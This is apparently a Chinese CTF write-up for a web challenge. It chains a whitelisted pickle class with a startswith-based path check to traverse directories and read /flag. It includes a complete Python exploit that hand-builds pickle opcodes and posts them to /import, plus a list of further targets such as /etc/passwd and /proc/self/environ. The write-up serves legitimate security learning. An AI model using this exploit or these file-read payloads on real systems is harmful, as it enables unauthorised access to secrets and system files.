# pickle_40K

- **入口**

`/api/export` 会签发一份 base64 的 pickle，解出来是 `app.relics.DispatchOrder` 实例

`/import` 的 profile 字段把它反序列化后，把对象字段回显到页面上

`/archive?name=public/edict_format.txt` 可以读公开档案，`../` 越界会被 403 拦掉

- **反序列化防护**

`app/edict_unpickler.py`

```python
_CORE_RELICS = ("DispatchOrder", "ServitorMemo", "ArchiveFragment")
_ADMINISTRATUM_RELICS = ("PuritySeal", "VoxPacket", "MissionCache",
                         "SanctionedReport", "RouteCipher")


class EdictUnpickler(pickle.Unpickler):
    REGISTERED_RELICS = {("app.relics", name)
                         for name in _CORE_RELICS + _ADMINISTRATUM_RELICS}

    def find_class(self, module: str, name: str):
        if (module, name) in self.REGISTERED_RELICS:
            return super().find_class(module, name)
        raise pickle.UnpicklingError(f"unregistered relic type: {module}.{name}")
```

路由里还有一道 `isinstance(loaded, DispatchOrder)`，异常回显只给类型名：

```python
machine spirit rejected the edict: UnpicklingError
machine spirit rejected the edict: FileNotFoundError
dispatch edict must contain a DispatchOrder
```

这就成了一个很好用的 oracle：

- GLOBAL os\.system / GLOBAL builtins\.list → UnpicklingError（没注册）

- GLOBAL app\.relics\.ArchiveFragment → 变成 dispatch edict must contain a DispatchOrder（类被放行了，只是类型不是 DispatchOrder）

枚举/猜测白名单里的类名，命中 ArchiveFragment \(一个在状态恢复时读档案文件的圣物\)

- **ArchiveFragment 的路径穿越**

`app/relics.py`

```python
def _vault_root() -> str:
    return os.path.join(os.path.dirname(os.path.abspath(__file__)), "relic_archives")


def _bind_vault_path(vault: str, marker: str) -> str:
    return os.path.join(vault, marker)


def _sanctioned(vault: str, candidate: str) -> bool:
    return candidate.startswith(vault)


def _read_scroll(candidate: str) -> str:
    with open(candidate, "r", encoding="utf-8", errors="replace") as fp:
        return fp.read()


class ArchiveFragment:
    def __init__(self, archive_path: str = "", fragment_id: str = "unindexed"):
        self.archive_path = archive_path
        self.fragment_id = fragment_id
        self.content = ""

    def __setstate__(self, state: dict[str, Any]):
        self.__dict__.update(_coerce_state(state))
        self.fragment_id = _clip(getattr(self, "fragment_id", "unindexed"), 48)
        self.content = ""
        self._restore_fragment()

    def _restore_fragment(self):
        marker = getattr(self, "archive_path", "")
        if not marker:
            return

        vault = _vault_root()
        candidate = _bind_vault_path(vault, marker)

        if not _sanctioned(vault, candidate):
            self.content = "archive path rejected"
            return

        self.content = _read_scroll(candidate)
```

两个问题叠加：

1. `os.path.join(vault, marker)` 只是字符串拼接，不规范化 `..`

2. `_sanctioned` 用 `str.startswith(vault)` 判断是否在 vault 内

所以 `marker = "../../../flag"` 时：

```python
candidate = /app/app/relic_archives/../../../flag
candidate.startswith("/app/app/relic_archives")  -> True   # 前缀校验通过
open(candidate) -> 实际打开 /flag
```

反过来 `marker = "/flag"` 会因为 `os.path.join` 遇到绝对路径直接丢弃前缀，变成 `/flag`，不以 `vault` 开头 → 返回 `archive path rejected`。所以必须用相对穿越。

顺带一提：`/archive` 路由用的是 `os.path.realpath` \+ `os.path.commonpath`，是安全的；只有 `relic` 恢复这条路径漏了。另外 `_vault_root()` 位于 `app/relic_archives`，向上3层就到 `/`，多写几个 `..` 也无所谓。

- **回显链**

**`__setstate__`** 恢复状态时就会调用 `_restore_fragment()` 读文件，内容存在 `content` 属性里；随后 `to_summary()` 会把它带出来。`app/`**`__init__`**`.py` 里：

```python
def stringify(value: Any, depth: int = 0) -> str:
    if depth >= 4:
        return f"<{type(value).__name__} depth limit>"
    if hasattr(value, "to_summary"):
        title, rows = value.to_summary()
        details = "; ".join(f"{key}={stringify(item, depth + 1)}" for key, item in rows)
        return f"{title} ({details})"
    ...
```

所以外层仍然放一个合法的 `DispatchOrder` 通过 `isinstance`，把 `ArchiveFragment` 挂在它的任意字段上（比如 `seal_id`），页面就会显示：

```python
档案碎片已恢复 (fragment_id=F1; archive_path=../../../flag; content=SYC{...})
```

DispatchOrder 的 pickle 是 NEWOBJ \+ BUILD 的形式（不经过`__init__`），手写协议 2 的 opcode 最直观：

```python
GLOBAL app.relics\nDispatchOrder\n
EMPTY_TUPLE NEWOBJ          # 不调用 __init__
EMPTY_DICT MARK ... SETITEMS BUILD
STOP
```

其中 `seal_id` 的值内嵌 `ArchiveFragment`：

```python
GLOBAL app.relics\nArchiveFragment\n
EMPTY_TUPLE NEWOBJ
EMPTY_DICT MARK
  "fragment_id"  "F1"
  "archive_path" "../../../flag"
SETITEMS BUILD
```

- **Exp**

```python
import base64, html, re, struct, sys, urllib.parse, urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://target:port/"
PATH = sys.argv[2] if len(sys.argv) > 2 else "../../../flag"


def uni(s: str) -> bytes:
    b = s.encode()
    return b"X" + struct.pack("<I", len(b)) + b


def fragment(path: str, fid: str = "F1") -> bytes:
    out = bytearray(b"capp.relics\nArchiveFragment\n)\x81}(")
    out += uni("fragment_id") + uni(fid)
    out += uni("archive_path") + uni(path)
    return bytes(out + b"ub")


FIELDS = ["seal_id", "clearance", "issued_by", "priority",
          "fleet", "regiment", "destination", "munitions"]


def build(path: str) -> bytes:
    out = bytearray(b"\x80\x02capp.relics\nDispatchOrder\n)\x81}(")
    for f in FIELDS:
        out += uni(f)
        out += fragment(path) if f == "seal_id" else uni("x")
    return bytes(out + b"ub.")


token = base64.b64encode(build(PATH)).decode()
body = urllib.parse.urlencode({"profile": token}).encode()
page = urllib.request.urlopen(BASE + "/import", data=body, timeout=20) \
                   .read().decode("utf-8", "replace")
page = html.unescape(page)

pre = re.search(r"<dt>seal_id</dt><dd><pre>(.*?)</pre>", page, re.S)
if not pre:
    print(page[:500])
    raise SystemExit(1)

summary = pre.group(1)
m = re.search(r"content=(.*)\)", summary, re.S)
print(m.group(1).strip() if m else summary)
```

读取别的文件只需要换路径

```python
../../../etc/passwd
../../../proc/self/cwd/app/relics.py
../../../proc/self/cwd/app/__init__.py
../../../proc/self/environ
```
